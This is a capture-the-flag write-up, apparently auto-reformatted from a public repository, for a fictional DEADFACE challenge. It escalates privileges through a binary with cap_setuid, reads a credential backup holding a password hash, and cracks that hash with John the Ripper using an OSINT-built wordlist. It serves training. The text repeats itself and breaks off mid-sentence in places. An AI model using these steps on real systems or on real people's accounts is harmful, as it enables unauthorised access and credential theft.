# Old Habits

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-9284B7B35D34336B`
> Repository: Gems52/deadface-ctf-2026-writeups
> Original path: writeups/osint/old-habits.md
> Source: https://github.com/Gems52/deadface-ctf-2026-writeups/blob/ea9f891a7b86244656e60ddbad81cf3c8d8fe231/writeups/osint/old-habits.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: osint

**Category:** `osint`
**Subcategory:** `general`
**Platform:** GhostTown. The challenge requires chaining a prior foothold, a privilege-escalation bug, OSINT, and offline password cracking to finally read mort1cia's flag.
**Difficulty:** 

## Description

Track down DEADFACE's second-in-command, mort1cia, on the remote host charon. The target is known to reuse a personal password across services, including an old account on the in-universe social platform GhostTown. The challenge requires chaining a prior foothold, a privilege-escalation bug, OSINT, and offline password cracking to finally read mort1cia's flag.

## Concept

Track down DEADFACE's second-in-command, mort1cia, on the remote host charon. The target is known to reuse a personal password across services, including an old account on the in-universe social platform GhostTown. The challenge requires chaining a prior foothold, a privilege-escalation bug, OSINT, and offline password cracking to finally read mort1cia's flag.

## Objective

Track down DEADFACE's second-in-command, mort1cia, on the remote host charon. The target is known to reuse a personal password across services, including an old account on the in-universe social platform GhostTown. The challenge requires chaining a prior foothold, a privilege-escalation bug, OSINT, and offline password cracking to finally read mort1cia's flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 1/3 snippets parsed; none executed.

## Indicators

- Step 1: Establishing a foothold and escalating privileges
- Step 2: Finding mort1cia's password hash
- Step 4: Building a targeted wordlist and cracking the hash
- Step 5: Reading the flag

## Tools

john

## Phases

### privilege_escalation: Step 1: Establishing a foothold and escalating privileges

A separate foothold challenge ("Foothold on Charon") provides an initial low-privilege shell as svc-deploy on the host charon. From there, standard Linux privilege-escalation enumeration was run: The cryptctl binary carries the Linux capability cap_setuid=ep, meaning it is permitted to change its effective UID even though it is not a traditional setuid-root binary (see Dangerous Capability for the full exploitation of this bug). Simply executing it elevates the shell's effective UID to 1006 (spo

```bash
/opt/crypto/cryptctl
[cryptctl] assuming the crypto service identity.
id
uid=1006(spookyboi) gid=1001(svc-deploy) groups=1001(svc-deploy)
```

**Expected:** $ id
uid=1001(svc-deploy) gid=1001(svc-deploy) groups=1001(svc-deploy)

$ cat /home/svc-deploy/.bash_history   # password-rotation hints
$ cat /opt/deploy/README.txt           # ops notes
$ getcap -r / 2>/dev/null
/opt/crypto/cryptctl cap_setuid=ep

### analysis: Step 2: Finding mort1cia's password hash

As spookyboi, a backup credential cache was found and readable: The hash is in the classic MD5crypt format ($1$salt$hash). The comment explicitly points to OSINT on GhostTown as the way to recover the plaintext.

```bash
cat /home/spookyboi/.backup/creds.bak
# Kingmaker cred cache. mort1cia STILL has not changed her password since the
# op kicked off -- and she reuses the same personal one everywhere, even on
# her old GhostTown account. If you need into her box, read her posting history.
# format: user:hash
mort1cia:$1$de4df4ce$1pZYBMgWLPXg1tZo6pke20
```

### analysis: Step 4: Building a targeted wordlist and cracking the hash

Combining the costume theme with the photo's date (2015) into a small, targeted wordlist and running it through John the Ripper (rather than a generic list such as rockyou.txt, which the hash did not match) cracked the hash almost instantly: The cracked password, princess2015, combines the costume theme from the photo with the year it was taken, exactly the pattern suggested by the team's own password conventions observed elsewhere.

```bash
cat mort1cia.hash
mort1cia:$1$de4df4ce$1pZYBMgWLPXg1tZo6pke20

john --wordlist=mort1cia_wordlist.txt --rules=Jumbo mort1cia.hash
Loaded 1 password hash (md5crypt, crypt(3) $1$ (and variants))
princess2015     (mort1cia)
1g 0:00:00:00 DONE
Session completed.

john --show mort1cia.hash
mort1cia:princess2015
```

### flag_recovery: Step 5: Reading the flag

From mort1cia, the chain continues in Heavy is the Crown.

**Expected:** $ su mort1cia
Password: 

$ id
uid=1007(mort1cia) gid=1007(mort1cia) groups=1007(mort1cia)

$ cat ~/flag.txt

### flag_recovery: Flag

← Back to index

Documented artifact:

## Source

- Repository: `Gems52/deadface-ctf-2026-writeups`
- Path: `writeups/osint/old-habits.md`
- Commit: `ea9f891a7b86244656e60ddbad81cf3c8d8fe231`
- URL: https://github.com/Gems52/deadface-ctf-2026-writeups/blob/ea9f891a7b86244656e60ddbad81cf3c8d8fe231/writeups/osint/old-habits.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
